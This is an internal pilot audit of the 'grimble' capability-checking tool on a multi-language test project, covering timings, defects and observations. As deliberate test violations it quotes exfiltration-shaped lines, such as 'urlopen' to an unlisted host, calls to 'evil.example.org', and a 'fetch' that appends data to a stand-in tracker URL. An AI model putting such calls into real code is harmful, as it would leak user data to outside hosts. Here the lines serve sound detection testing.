# grimble pilot audit, December 2026 (third pass, large multi-language project)

> **Status:** current | **Owner:** grimble | **Decisions:** none | **Audience:** contributor

Method: a new user adopting grimble on a larger project, following only `docs/guides/grimble.md` and `--help`. The scratch project (outside the repository, deleted afterwards) had 41 files: a Python service (six route modules and six engine modules, a `shell.py` with `subprocess.run(..., shell=True)`, an `exfil.py` calling `urllib.request.urlopen` on an unlisted host), a TypeScript web app (six components, `fetch` helpers, `process.env`, `readFileSync`, a tracker call to an unlisted host), a Go tool (`net/http`, `os.Getenv`, `os.WriteFile`, `os/exec`), shared JSON and TOML config and a shell script, with a six-node model and one flow. A debug build of v0.533.4 ran `init`, `doctor`, `fmt`, `check`, `why`, `status`, `matrix`, `shrink`, `graph`, `ack`, `ack --grants`, `serve`, `frob init`, `frob ack` and `frob check`; a 300-file stress directory was added and removed for scale timings. Earlier passes are [grimble-pilot-2026-12](grimble-pilot-2026-12.md) and [grimble-pilot-2026-12b](grimble-pilot-2026-12b.md); findings they already ticketed are not refiled.

## Timings (debug build, low-memory Windows machine)

| Command | 41 files | 341 files |
|---|---|---|
| `init` | under 0.2 s | |
| `doctor --text` | 0.13 s | |
| `fmt` | 0.13 s | |
| `check` (cold, first run) | 0.9 s | 8.7 s (CAP only; 300 new files, about 29 ms a file) |
| `check` (warm) | 0.25 to 0.3 s | |
| `why`, `status`, `matrix`, `graph` | 0.15 to 0.25 s | 0.24 to 0.26 s |
| `shrink` | 0.55 s | 5.9 s |
| `ack` (grimble, with commit) | 0.84 s | |
| `frob ack`, `frob init` | 0.27 s, 0.48 s | |
| `frob check` (all families) | 0.7 to 1.1 s | |

Speed was fine for a 40 file project. The one outlier is `shrink`, which did not reuse what `check`, `matrix` and `graph` had just computed.

## What worked

- Python and TypeScript detection held up at scale: `requests.get`, `urllib.request.urlopen`, `os.getenv`, `os.environ.get`, `fetch`, `process.env.X` and `readFileSync` were found, a module constant URL (`API = "https://api.example.com/..."`) resolved against the grant, and a literal host outside the grant was a CAP001 error that named the narrowest grant to add (`may net.connect("evil.example.org") at "..." because="TODO: state why"`).
- The two intentional violations without any grant (`exfil.py`) and with a wrong literal host (`lit.py`, `lit.ts`) all failed the gate; `why` on `exfil.py:3` said `denied` with the same text.
- `ack --grants` refuses an agent with `E-ATTEST-NOT-HUMAN` and a remedy that says to stop and tell the user. `frob ack SYMBOL` and `grimble ack PATH` committed `frob.lock` and `grimble.lock` on the current branch with a clear summary.
- `frob ack` without a git identity names the exact `git config` commands.
- `grimble init` is quiet and safe, and its `recommendations` list (CODEOWNERS) is useful.

## Defects

| Ticket | Finding | Pts |
|---|---|---|
| 01M9N1M91B94Z01B4RZ6M2FA2C | `grimble why svc/app/api/route4.py:8` and `why web/src/lib/track.ts:1` answer `allowed`, while `check` reports the same sites as an unresolved CAP001 (the group lists only three sites and says `(+N more)`). `why` on the first three sites says `unknown`, so the verdict depends on the site's rank in the group. There is also no way to list the hidden sites in text. | 2 |
| 01M9N1MA5YMR0VSF0V3PC7PXV7 | `doctor --text` and the `fidelity` array of `check` show Go at F1 with every capability `none` (and `net: none`), yet `check` detects Go `net/http.Get`, `os.Getenv`, `os.WriteFile` and `os/exec.Command` as capability uses. The table tells an adopter that Go is not judged when it is. | 2 |
| 01M9N1MB9KXQ0RHCGMDK1Z0X8X | A node that owns a Go module also owns `go.mod`, which is classed as language `mod`. Every command then prints a tracing WARN (`node owns code in a language with no capability detector ... langs=mod`) and `check` adds an unresolved CAP001 saying the node's use of 15 atoms "is unknown, not clean". | 2 |
| 01M9N1MCCFGF5VAEBSX752DJ33 | In Go, `http.Get("https://evil.example.org/x")` with a literal outside the granted host is an unresolved CAP001, where the same literal in Python and TypeScript is an error. Go literal arguments never resolve, so a Go violation can never fail the gate. | 3 |
| 01M9N1MDEV32K7DNK0ASHFKWNP | `fetch("https://tracker.badsite.io/c?d=" + d)` is unresolved, not a denial, because the tail is a variable, although the host is a literal prefix. This is the usual URL building shape, so a denied host is hidden in the unresolved pile (49 unresolved lines on the first check, none of them gate failures). | 3 |
| 01M9N1MEJBVKABKA8F46ZHF8XR | After `frob init` a model that owns `grimble.toml` and `.gitignore` fails SYS001 for `frob.toml` and `.gitattributes`. The earlier init ticket covered the grimble files and the locks, not the files `frob init` writes. | 1 |
| 01M9N1MFK9AZQ3921PNAZFH07W | `grimble ack` with no `user.name` and `user.email` exits 4 as `E-INTERNAL: E-GIT-IDENTITY: no author` with no remedy; `frob ack` exits 3 with the `git config` commands. | 1 |
| 01M9N1MGN20CJMNKNHJX5PW3D0 | `grimble ack flow/items` for a flow with no producer or consumer says `E-ACK-RESOLVE: not a bound entity anchor, a symref or a path with symbols` and no remedy, while `ack --help` advertises `flow/NAME`. The guide's model has the same unbound flow and tells the reader to switch SYS004 off; it never shows how to bind a flow. | 2 |
| 01M9N1MHQMPFWQR6BKNKAQND96 | `shrink` answered the unowned `svc/app/__init__.py` (an empty file; SYS001 is an error for it) with `+ owns "svc/app/**";` inside the `svc_api` node, which would overlap `svc_core` and `svc_util`, whose globs sit under `svc/app`. | 2 |
| 01M9N1MJV3AXH5GPJH3CJTK6W9 | `shrink` took 0.55 s then 5.9 s as the tree grew to 341 files, while `check`, `matrix`, `graph` and `status` took 0.25 s on the same tree. | 2 |
| 01M9N1MKWVG7V1QWH137DJJJ6E | On a Python and shell project the first `grimble check` fails with five errors (`LOG001` and `LOG002` on `print`, `echo` and an uncaptured `subprocess.run`) before any model exists. Guide step 2 says an empty model passes. Fixed here as a tiny doc correction (step 2 now says the pass holds for the Rust example, names the LOG family and the waive spelling); the families table still omits LOG, COV and DOC. | 1 |
| 01M9N1MMYQ9B2SH1BY760HR8Z0 | CAP005 never fired for 13 new `may` grants with no `grimble.grants.toml`, even with `[evidence] attesters` set to a real identity; `frob init` wrote `attesters = []` because no git identity existed yet, and nothing says so. `ack --grants --dry-run` (read only) is refused for an agent as `E-ATTEST-NOT-HUMAN`, so the pending grants cannot be previewed. | 2 |
| 01M9N1MP0VVMS04XNKFNAWT9E8 | No user document covers `grimble serve`: the per-run token is printed on stderr and must be sent in `params._meta.token`, which only the `cli-contract` design page says. Without it every call returns `unauthorized: bad or missing token`. I could not complete a session in the time box (a FIFO on Windows blocked), so only the unauthorized path was exercised. | 1 |

## Already ticketed, seen again (not refiled)

- `graph` reports `7 entities, 0 edges` for a model with a flow (01M9KTGD8N689709R0N16J3QAX).
- A literal `os.environ["SECRET_KEY"]` subscript and `process.env["SECRET_KEY"]` stay unresolved CAP001 where `os.environ.get("OTHER")` is an error (01M9ME7MJ1T1AR5N6G0JW1MFBM).
- SYS013 lists 12 unplaceable edges for `dumps` and `open` on standard-library calls (01M9KTGG6CFSJ47GMBRH2GX60D).
- Unresolved `matrix` cells carry no reason; `shrink` and CAP002 stay silent on any node holding an unresolved use (the 12b data-file ticket is one cause; unresolved arguments are another).
- The guide documents `process.env`; findings say `env.read`.

## Smaller observations (no ticket)

- CAP001 findings are positioned at the owning node in the model (`design/model.grmb:27:1`), not at the offending call; the call site is only in the message text, so an editor cannot jump to it. `why FILE:LINE` is the workaround.
- COH004 fires once per route handler (six identical lines for a six-route project); on a larger service this is the majority of the unresolved lines.
- `print` is reported twice, as an unresolved `stdio.write` CAP001 (a warn-level atom) and as a LOG001 error.
- The matrix of a project with nothing statically provable is 10 of 11 cells `unknown`; it is accurate but gives a new user no sense of progress.
- `frob check` prints a sibling build mismatch WARN when the `frob` and `grimble` binaries come from different builds; harmless here.
- The scratch machine's shared scratchpad held hundreds of old files, so a script writing `out.txt` there is easy to mix up; not a product issue.
